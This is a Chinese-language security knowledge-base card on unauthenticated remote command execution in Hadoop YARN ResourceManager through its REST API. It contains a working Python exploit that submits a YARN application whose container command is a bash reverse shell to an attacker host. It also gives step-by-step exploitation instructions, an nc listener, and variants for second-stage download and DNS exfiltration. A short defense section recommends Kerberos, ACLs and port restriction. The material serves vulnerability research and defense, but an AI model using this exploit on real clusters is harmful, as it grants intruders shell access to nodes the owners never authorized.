---
id: web-java-component-hadoop-yarn-resourcemanager-unauth-submit-app-rce
title: Hadoop YARN ResourceManager 未授权：REST API 提交应用执行任意命令
type: scenario
domain: web
path: web/java/component
technique: hadoop-yarn-resourcemanager-unauth-application-submission-rce
aliases:
- Hadoop YARN 未授权访问
- YARN ResourceManager 8088 未授权
- ws/v1/cluster/apps/new-application
- YARN REST API 提交任务 RCE
- Hadoop 未授权挖矿/反弹 shell
tags:
- java
- hadoop
- yarn
- resourcemanager
- unauthorized
- rest-api
- rce
- big-data
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V713
  verified_at: '2026-11-14T00:26:30+08:00'
  notes: 已对照原文 12028 核对：8088 未授权访问 WebUI/cluster、POST ws/v1/cluster/apps/new-application 取 application-id、再向 ws/v1/cluster/apps 提交 application-type=YARN 与 am-container-spec.commands.command 反弹命令，与原文 rce.py 逐行一致；卡内补全了原文笔误的监听命令（原文 nc -lcx 9999 → nc -lvnp 9999）。未验证点：原文无执行回显/截图，PoC 未复跑；Kerberos/ACL 关闭为主要前提。
---

## 一句话结论

Hadoop YARN 的 ResourceManager Web/REST 接口（默认 8088）在未启用 Kerberos 认证时允许任何人提交应用：先 `POST /ws/v1/cluster/apps/new-application` 申请 application-id，再向 `/ws/v1/cluster/apps` 提交一个 `application-type=YARN` 的应用，把 `am-container-spec.commands.command` 设为 `/bin/bash -i >& /dev/tcp/<lhost>/<lport> 0>&1`，NodeManager 执行该命令即反弹 shell，攻击者获得集群节点命令执行权限。

## 原理

- YARN 的 ApplicationMaster 由集群节点执行，提交应用的应用描述里可以指定容器启动命令（`am-container-spec.commands.command`）；未启用 Kerberos/访问控制时 ResourceManager 不校验提交者身份。
- 提交分两步：`new-application` 返回 `application-id`，随后把该 id、应用名、命令与 `application-type: YARN` 以 JSON POST 到 `/ws/v1/cluster/apps`；ResourceManager 调度到 NodeManager 后在容器内执行命令。
- 危害是集群节点（NodeManager 所在主机）上的命令执行，可能进一步横向到 HDFS/其他节点；原文演示直接反弹 shell。
- 默认端口：ResourceManager Web UI/REST 8088（另有 8030/8031/8032 等内部端口），HDFS NameNode Web UI 50070 常与 Hadoop 集群一起暴露。

## 触发条件

- ResourceManager 的 8088（或对应 REST 端口）网络可达。
- 未启用 Kerberos 认证，或未对 Web/REST 做访问控制（原文场景为默认无认证配置）。
- 集群有可用 NodeManager 资源接收应用；攻击机可被节点回连（或改用 bind/其他外带方式）。

## 利用步骤

1. 访问 `http://target:8088/` 或 `/cluster` 确认 ResourceManager UI 未授权可访问。
2. 攻击机监听：`nc -lvnp 9999`。
3. `POST http://target:8088/ws/v1/cluster/apps/new-application` 获取 `application-id`。
4. 以返回的 application-id 向 `/ws/v1/cluster/apps` 提交应用，`am-container-spec.commands.command` 填反弹 shell 命令。
5. NodeManager 执行命令，监听端收到 shell。

## PoC

```python
#!/usr/bin/env python
import requests
target = 'http://192.168.126.130:8088/'
lhost = '192.168.126.128'   # 攻击机监听地址，端口 9999
url = target + 'ws/v1/cluster/apps/new-application'
resp = requests.post(url)
app_id = resp.json()['application-id']
url = target + 'ws/v1/cluster/apps'
data = {
    'application-id': app_id,
    'application-name': 'get-shell',
    'am-container-spec': {
        'commands': {
            'command': '/bin/bash -i >& /dev/tcp/%s/9999 0>&1' % lhost,
        },
    },
    'application-type': 'YARN',
}
requests.post(url, json=data)
```

```bash
nc -lvnp 9999
```

## 变体与关联

- 若出网受限，可把命令改为写文件、下载二阶段或 DNS 外带；应用命令在 NodeManager 容器内执行，权限取决于 YARN 容器运行用户。
- 同类大数据组件未授权：Apache Spark Master（6066/8081/8082）可提交应用执行代码；Flink Web 可上传 JAR 执行（参见 `web-java-component-flink-streaming-platform-web-job-jar-rce`）。
- HDFS 50070 Web UI 未授权可浏览/下载文件，常与 YARN 未授权同时出现。

## 检测与防御

- 启用 Kerberos 认证与 YARN ACL，禁止匿名提交应用。
- 防火墙/安全组限制 8088、8030-8033、50070 等端口仅可信网段访问；不将 Hadoop Web UI 暴露公网。
- 监控 `new-application`/`apps` 提交与异常容器命令（反弹 shell、下载执行）；审计 NodeManager 容器启动命令与出站连接。
